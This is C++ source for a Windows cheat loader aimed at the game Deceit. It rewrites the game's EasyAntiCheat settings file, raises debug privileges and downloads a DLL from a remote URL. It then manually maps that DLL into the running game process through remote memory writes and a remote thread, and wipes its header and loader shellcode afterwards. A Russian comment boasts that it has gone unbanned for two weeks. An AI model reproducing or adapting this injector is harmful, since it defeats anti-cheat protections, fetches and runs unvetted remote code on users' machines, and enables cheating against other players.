#include <windows.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <string>
#include <fstream>
#include <shlwapi.h>
#include <wininet.h>
#include <iostream>
#include <ShlObj_core.h>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "Shell32.lib")

#ifdef _WIN64
typedef BOOL(WINAPI* f_RtlAddFunctionTable)(RUNTIME_FUNCTION*, DWORD, DWORD64);
#endif

typedef HMODULE(WINAPI* f_LoadLibraryA)(LPCSTR);
typedef FARPROC(WINAPI* f_GetProcAddress)(HMODULE, LPCSTR);
typedef BOOL(WINAPI* f_DLL_ENTRY_POINT)(HINSTANCE, DWORD, LPVOID);

struct MANUAL_MAPPING_DATA {
    f_LoadLibraryA pLoadLibraryA;
    f_GetProcAddress pGetProcAddress;
#ifdef _WIN64
    f_RtlAddFunctionTable pRtlAddFunctionTable;
#endif
    BYTE* pbase;
    DWORD fdwReasonParam;
    LPVOID reservedParam;
    bool SEHSupport;
    HINSTANCE hMod;
};

#pragma runtime_checks( "", off )
#pragma optimize( "", off )
void __stdcall Shellcode(MANUAL_MAPPING_DATA* pData) {
    if (!pData) {
        pData->hMod = (HINSTANCE)0x404040;
        return;
    }

    BYTE* pBase = pData->pbase;
    auto* pDos = (IMAGE_DOS_HEADER*)pBase;
    auto* pNt = (IMAGE_NT_HEADERS*)(pBase + pDos->e_lfanew);
    auto* pOpt = &pNt->OptionalHeader;

    auto _LoadLibraryA = pData->pLoadLibraryA;
    auto _GetProcAddress = pData->pGetProcAddress;
#ifdef _WIN64
    auto _RtlAddFunctionTable = pData->pRtlAddFunctionTable;
#endif
    auto _DllMain = (f_DLL_ENTRY_POINT)(pBase + pOpt->AddressOfEntryPoint);

    uintptr_t ImageBase = pOpt->ImageBase;
    ptrdiff_t LocationDelta = (uintptr_t)pBase - ImageBase;
    if (LocationDelta != 0 && pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size) {
        auto* pRelocData = (IMAGE_BASE_RELOCATION*)(pBase + pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);
        const auto* pRelocEnd = (IMAGE_BASE_RELOCATION*)((uintptr_t)pRelocData + pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size);
        while (pRelocData < pRelocEnd && pRelocData->SizeOfBlock) {
            UINT AmountOfEntries = (pRelocData->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            WORD* pRelativeInfo = (WORD*)(pRelocData + 1);
            for (UINT i = 0; i != AmountOfEntries; ++i, ++pRelativeInfo) {
#ifdef _WIN64
                if ((*pRelativeInfo >> 12) == IMAGE_REL_BASED_DIR64) {
                    ULONGLONG* pPatch = (ULONGLONG*)(pBase + pRelocData->VirtualAddress + ((*pRelativeInfo) & 0xFFF));
                    *pPatch += (ULONGLONG)LocationDelta;
                }
#else
                if ((*pRelativeInfo >> 12) == IMAGE_REL_BASED_HIGHLOW) {
                    DWORD* pPatch = (DWORD*)(pBase + pRelocData->VirtualAddress + ((*pRelativeInfo) & 0xFFF));
                    *pPatch += (DWORD)LocationDelta;
                }
#endif
            }
            pRelocData = (IMAGE_BASE_RELOCATION*)((BYTE*)pRelocData + pRelocData->SizeOfBlock);
        }
    }

    if (pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size) {
        auto* pImportDescr = (IMAGE_IMPORT_DESCRIPTOR*)(pBase + pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
        while (pImportDescr->Name) {
            char* szMod = (char*)(pBase + pImportDescr->Name);
            HINSTANCE hDll = _LoadLibraryA(szMod);
            ULONG_PTR* pThunkRef = (ULONG_PTR*)(pBase + pImportDescr->OriginalFirstThunk);
            ULONG_PTR* pFuncRef = (ULONG_PTR*)(pBase + pImportDescr->FirstThunk);
            if (!pThunkRef) pThunkRef = pFuncRef;
            for (; *pThunkRef; ++pThunkRef, ++pFuncRef) {
                if (IMAGE_SNAP_BY_ORDINAL(*pThunkRef)) {
                    *pFuncRef = (ULONG_PTR)_GetProcAddress(hDll, (LPCSTR)(*pThunkRef & 0xFFFF));
                }
                else {
                    auto* pImport = (IMAGE_IMPORT_BY_NAME*)(pBase + (*pThunkRef));
                    *pFuncRef = (ULONG_PTR)_GetProcAddress(hDll, pImport->Name);
                }
            }
            ++pImportDescr;
        }
    }

    if (pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].Size) {
        auto* pTLS = (IMAGE_TLS_DIRECTORY*)(pBase + pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress);
        auto* pCallback = (PIMAGE_TLS_CALLBACK*)(pTLS->AddressOfCallBacks);
        for (; pCallback && *pCallback; ++pCallback)
            (*pCallback)(pBase, DLL_PROCESS_ATTACH, nullptr);
    }

#ifdef _WIN64
    if (pData->SEHSupport && pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size) {
        pData->pRtlAddFunctionTable(
            (RUNTIME_FUNCTION*)(pBase + pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress),
            pOpt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size / sizeof(RUNTIME_FUNCTION),
            (DWORD64)pBase
        );
    }
#endif

    _DllMain((HINSTANCE)pBase, pData->fdwReasonParam, pData->reservedParam);
    pData->hMod = (HINSTANCE)pBase;
}
#pragma runtime_checks( "", on )
#pragma optimize( "", on )

bool IsCorrectTargetArchitecture(HANDLE hProc) {
    BOOL bTarget = FALSE;
    if (!IsWow64Process(hProc, &bTarget)) return false;
    BOOL bHost = FALSE;
    IsWow64Process(GetCurrentProcess(), &bHost);
    return (bTarget == bHost);
}

DWORD GetProcessIdByName(wchar_t* name) {
    PROCESSENTRY32 entry;
    entry.dwSize = sizeof(PROCESSENTRY32);
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, NULL);
    if (snapshot == INVALID_HANDLE_VALUE) return 0;
    if (Process32First(snapshot, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, name) == 0) {
                CloseHandle(snapshot);
                return entry.th32ProcessID;
            }
        } while (Process32Next(snapshot, &entry));
    }
    CloseHandle(snapshot);
    return 0;
}

bool DownloadDLL(const wchar_t* url, const wchar_t* localPath) {
    HINTERNET hInternet = InternetOpenW(L"Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return false;

    HINTERNET hURL = InternetOpenUrlW(hInternet, url, NULL, 0, INTERNET_FLAG_RELOAD | INTERNET_FLAG_PRAGMA_NOCACHE, 0);
    if (!hURL) {
        InternetCloseHandle(hInternet);
        return false;
    }

    FILE* file = _wfopen(localPath, L"wb");
    if (!file) {
        InternetCloseHandle(hURL);
        InternetCloseHandle(hInternet);
        return false;
    }

    char buffer[4096];
    DWORD bytesRead = 0;
    bool success = true;
    while (InternetReadFile(hURL, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        if (fwrite(buffer, 1, bytesRead, file) != bytesRead) {
            success = false;
            break;
        }
    }
    fclose(file);
    InternetCloseHandle(hURL);
    InternetCloseHandle(hInternet);

    if (!success) DeleteFileW(localPath);
    return success;
}

bool ManualMapDll(HANDLE hProc, BYTE* pSrcData, SIZE_T FileSize, bool ClearHeader = true, bool ClearNonNeededSections = true, bool AdjustProtections = true, bool SEHExceptionSupport = true, DWORD fdwReason = DLL_PROCESS_ATTACH, LPVOID lpReserved = nullptr) {
    IMAGE_DOS_HEADER* pDos = (IMAGE_DOS_HEADER*)pSrcData;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return false;

    IMAGE_NT_HEADERS* pNt = (IMAGE_NT_HEADERS*)(pSrcData + pDos->e_lfanew);
    IMAGE_FILE_HEADER* pFile = &pNt->FileHeader;
#ifdef _WIN64
    if (pFile->Machine != IMAGE_FILE_MACHINE_AMD64) return false;
#else
    if (pFile->Machine != IMAGE_FILE_MACHINE_I386) return false;
#endif

    IMAGE_OPTIONAL_HEADER* pOpt = &pNt->OptionalHeader;
    BYTE* pTargetBase = (BYTE*)VirtualAllocEx(hProc, nullptr, pOpt->SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pTargetBase) return false;

    DWORD oldp = 0;
    VirtualProtectEx(hProc, pTargetBase, pOpt->SizeOfImage, PAGE_EXECUTE_READWRITE, &oldp);

    MANUAL_MAPPING_DATA data = { 0 };
    data.pLoadLibraryA = LoadLibraryA;
    data.pGetProcAddress = GetProcAddress;
#ifdef _WIN64
    data.pRtlAddFunctionTable = (f_RtlAddFunctionTable)RtlAddFunctionTable;
#else 
    SEHExceptionSupport = false;
#endif
    data.pbase = pTargetBase;
    data.fdwReasonParam = fdwReason;
    data.reservedParam = lpReserved;
    data.SEHSupport = SEHExceptionSupport;

    if (!WriteProcessMemory(hProc, pTargetBase, pSrcData, min((SIZE_T)0x1000, FileSize), nullptr)) {
        VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
        return false;
    }

    IMAGE_SECTION_HEADER* pSection = IMAGE_FIRST_SECTION(pNt);
    for (UINT i = 0; i < pFile->NumberOfSections; ++i, ++pSection) {
        if (pSection->SizeOfRawData) {
            if (!WriteProcessMemory(hProc, pTargetBase + pSection->VirtualAddress,
                pSrcData + pSection->PointerToRawData,
                pSection->SizeOfRawData, nullptr)) {
                VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
                return false;
            }
        }
    }

    BYTE* MappingDataAlloc = (BYTE*)VirtualAllocEx(hProc, nullptr, sizeof(MANUAL_MAPPING_DATA), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!MappingDataAlloc) {
        VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
        return false;
    }

    if (!WriteProcessMemory(hProc, MappingDataAlloc, &data, sizeof(data), nullptr)) {
        VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
        return false;
    }

    void* pShellcode = VirtualAllocEx(hProc, nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pShellcode) {
        VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
        return false;
    }

    if (!WriteProcessMemory(hProc, pShellcode, (void*)Shellcode, 0x1000, nullptr)) {
        VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, pShellcode, 0, MEM_RELEASE);
        return false;
    }

    HANDLE hThread = CreateRemoteThread(hProc, nullptr, 0, (LPTHREAD_START_ROUTINE)pShellcode, MappingDataAlloc, 0, nullptr);
    if (!hThread) {
        VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
        VirtualFreeEx(hProc, pShellcode, 0, MEM_RELEASE);
        return false;
    }
    CloseHandle(hThread);

    HINSTANCE hCheck = NULL;
    while (!hCheck) {
        DWORD exitcode = 0;
        if (!GetExitCodeProcess(hProc, &exitcode) || exitcode != STILL_ACTIVE) {
            VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
            VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
            VirtualFreeEx(hProc, pShellcode, 0, MEM_RELEASE);
            return false;
        }

        MANUAL_MAPPING_DATA data_checked = { 0 };
        ReadProcessMemory(hProc, MappingDataAlloc, &data_checked, sizeof(data_checked), nullptr);
        hCheck = data_checked.hMod;

        if (hCheck == (HINSTANCE)0x404040) {
            VirtualFreeEx(hProc, pTargetBase, 0, MEM_RELEASE);
            VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
            VirtualFreeEx(hProc, pShellcode, 0, MEM_RELEASE);
            return false;
        }
        Sleep(10);
    }

    BYTE* emptyBuffer = (BYTE*)calloc(1, 0x1000);
    if (emptyBuffer) {
        if (ClearHeader) WriteProcessMemory(hProc, pTargetBase, emptyBuffer, 0x1000, nullptr);
        WriteProcessMemory(hProc, pShellcode, emptyBuffer, 0x1000, nullptr);
        free(emptyBuffer);
    }

    VirtualFreeEx(hProc, pShellcode, 0, MEM_RELEASE);
    VirtualFreeEx(hProc, MappingDataAlloc, 0, MEM_RELEASE);
    return true;
}

bool PatchEACSettings(const std::wstring& deceitPath) {
    std::wstring settingsPath = deceitPath + L"\\EasyAntiCheat\\Settings.json";
    CreateDirectoryW((deceitPath + L"\\EasyAntiCheat").c_str(), nullptr);

    const char* content = R"({
	"productid"										: "easffd",
	"sandboxid"										: "1337",
	"deploymentid"									: "420",
	"title"											: "Deceit",
	"executable"									: "bin\\win_x64\\Deceit.exe",
	"logo_position"									: "bottom-left",
	"parameters"									: "-project \"Deceit.crygame\"",
	"use_cmdline_parameters"						: "0",
	"working_directory"								: "",
	"wait_for_game_process_exit"					: "0",
	"hide_splash_screen"							: "0",
	"hide_ui_controls"								: "0",
	"requested_splash"                              : "EasyAntiCheat\\SplashScreen.png"
})";

    FILE* f = _wfopen(settingsPath.c_str(), L"wb");
    if (!f) return false;
    fwrite(content, 1, strlen(content), f);
    fclose(f);
    return true;
}

int wmain() {
    std::wstring deceitPath = L"C:\\Program Files (x86)\\Steam\\steamapps\\common\\Deceit";
    DWORD attrib = GetFileAttributesW(deceitPath.c_str());
    if (attrib != INVALID_FILE_ATTRIBUTES && (attrib & FILE_ATTRIBUTE_DIRECTORY)) {
        PatchEACSettings(deceitPath);
    }

    const wchar_t* targetProcessName = L"deceit.exe";
    const wchar_t* dllUrl = L"https://github.com/dearthrov  "; // для ксго вроде работает, кс2 детект. Deceit уже 2 недели не банит фулл рейдж играл :)

    DWORD PID = GetProcessIdByName(const_cast<wchar_t*>(targetProcessName));
    if (PID != 0) {
        MessageBoxW(NULL, L"Deceit уже запущен! Перезапустите игру.", L"Ошибка", MB_ICONERROR | MB_OK);
        return -1;
    }

    while (PID == 0) {
        Sleep(1000);
        PID = GetProcessIdByName(const_cast<wchar_t*>(targetProcessName));
    }

    Sleep(3000);

    HANDLE hToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        TOKEN_PRIVILEGES priv = { 0 };
        priv.PrivilegeCount = 1;
        priv.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &priv.Privileges[0].Luid);
        AdjustTokenPrivileges(hToken, FALSE, &priv, 0, NULL, NULL);
        CloseHandle(hToken);
    }

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, PID);
    if (!hProc) {
        return -2;
    }

    if (!IsCorrectTargetArchitecture(hProc)) {
        CloseHandle(hProc);
        MessageBoxW(NULL, L"Обратитесь с ошибкой к разработчику, 0x42529. contact!", L"Ошибка", MB_ICONERROR | MB_OK);
        return -3;
    }

    wchar_t tempPath[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tempPath) || !PathAppendW(tempPath, L"~tmp.dll")) {
        CloseHandle(hProc);
        return -4;
    }

    if (!DownloadDLL(dllUrl, tempPath)) {
        CloseHandle(hProc);
        return -5;
    }

    std::ifstream File(tempPath, std::ios::binary | std::ios::ate);
    if (!File) {
        CloseHandle(hProc);
        DeleteFileW(tempPath);
        return -6;
    }

    SIZE_T FileSize = (SIZE_T)File.tellg();
    if (FileSize < 0x1000) {
        File.close();
        CloseHandle(hProc);
        DeleteFileW(tempPath);
        return -7;
    }

    BYTE* pSrcData = new BYTE[FileSize];
    File.seekg(0, std::ios::beg);
    File.read((char*)pSrcData, FileSize);
    File.close();

    bool injected = ManualMapDll(hProc, pSrcData, FileSize);
    delete[] pSrcData;
    CloseHandle(hProc);
    DeleteFileW(tempPath);

    if (injected) {
        return 0;
    }
    else {
        return -8;
    }
}